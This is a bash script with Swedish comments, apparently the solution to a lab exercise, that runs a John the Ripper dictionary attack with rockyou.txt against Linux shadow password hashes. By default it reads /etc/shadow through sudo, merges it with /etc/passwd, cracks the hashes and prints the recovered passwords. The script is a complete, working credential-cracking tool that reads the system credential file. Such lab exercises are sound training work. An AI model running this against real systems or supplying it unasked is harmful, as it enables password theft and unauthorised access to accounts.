#!/bin/bash
# Genomför en ordlisteattack (dictionary attack) med John the Ripper mot en
# Linux shadow-post (t.ex. yescrypt, $y$, eller SHA-512 crypt, $6$),
# med rockyou.txt som ordlista.
#
# Användning:
#   ./solve-shadow-john.sh [SHADOW_INDATA] [ORDLISTA]
#
#   SHADOW_INDATA  Antingen sökvägen till en fil med en eller flera
#                  shadow-poster (en post per rad, t.ex. /etc/shadow),
#                  eller en enskild shadow-rad skickad som citerad sträng.
#                  Standard: /etc/shadow (kräver sudo för att läsa).
#   ORDLISTA       Sökväg till ordlistan. Standard:
#                  /usr/share/wordlists/rockyou.txt

SHADOW_INPUT="${1:-/etc/shadow}"
WORDLIST="${2:-/usr/share/wordlists/rockyou.txt}"
WORDLIST_GZ="${WORDLIST}.gz"

if ! command -v john &> /dev/null; then
    echo "ERROR: john (John the Ripper) är inte installerat!"
    echo "Installera med: sudo apt install john"
    exit 1
fi

# Säkerställ att ordlistan finns tillgänglig, packa upp .gz vid behov
if [ ! -f "$WORDLIST" ]; then
    if [ -f "$WORDLIST_GZ" ]; then
        echo "[*] Packar upp $WORDLIST_GZ ..."
        sudo gunzip -k "$WORDLIST_GZ"
    else
        echo "ERROR: Hittar varken $WORDLIST eller $WORDLIST_GZ"
        exit 1
    fi
fi

WORKDIR=$(mktemp -d)
UNSHADOWED="$WORKDIR/unshadowed.txt"
trap 'rm -rf "$WORKDIR"' EXIT

echo "=== John the Ripper - ordlisteattack mot shadow-hashar ==="

# Om vi kör mot det riktiga /etc/shadow och unshadow samt /etc/passwd finns
# tillgängliga används den officiella metoden från övningen.
if [ "$SHADOW_INPUT" = "/etc/shadow" ] && command -v unshadow &> /dev/null && [ -r /etc/passwd ]; then
    echo "[*] Slår ihop /etc/passwd och /etc/shadow med unshadow ..."
    sudo unshadow /etc/passwd /etc/shadow > "$UNSHADOWED"
    count=$(wc -l < "$UNSHADOWED")
else
    # Annars: läs shadow-posterna (från fil eller som en citerad rad) och
    # extrahera fält 1 (användarnamn) och fält 2 (hash) manuellt.
    echo "[*] Extraherar användarnamn och hashsträng ur indatan ..."
    if [ -f "$SHADOW_INPUT" ]; then
        if [ -r "$SHADOW_INPUT" ]; then
            SHADOW_LINES=$(cat "$SHADOW_INPUT")
        else
            SHADOW_LINES=$(sudo cat "$SHADOW_INPUT")
        fi
    else
        SHADOW_LINES="$SHADOW_INPUT"
    fi

    : > "$UNSHADOWED"
    count=0
    while IFS= read -r line; do
        [ -z "$line" ] && continue
        user=$(echo "$line" | cut -d: -f1)
        hash=$(echo "$line" | cut -d: -f2)

        # Hoppa över poster utan ett riktigt hashvärde (t.ex. *, !, !! eller tomt)
        case "$hash" in
            ""|"*"|"!"|"!"*) continue ;;
        esac

        echo "${user}:${hash}" >> "$UNSHADOWED"
        count=$((count + 1))
    done <<< "$SHADOW_LINES"
fi

if [ "$count" -eq 0 ]; then
    echo "ERROR: Hittade inga giltiga shadow-poster att knäcka."
    exit 1
fi

echo "[*] $count post(er) sparade i en tillfällig arbetsfil."
echo "[*] Startar John the Ripper med ordlista: $WORDLIST"
echo "=================="

john --wordlist="$WORDLIST" "$UNSHADOWED"

echo "[!] Knäckta lösenord (--show):"
echo "=================="
john --show "$UNSHADOWED"
echo "=================="
echo "[*] John the Ripper körning slutförd! Allt OK!"
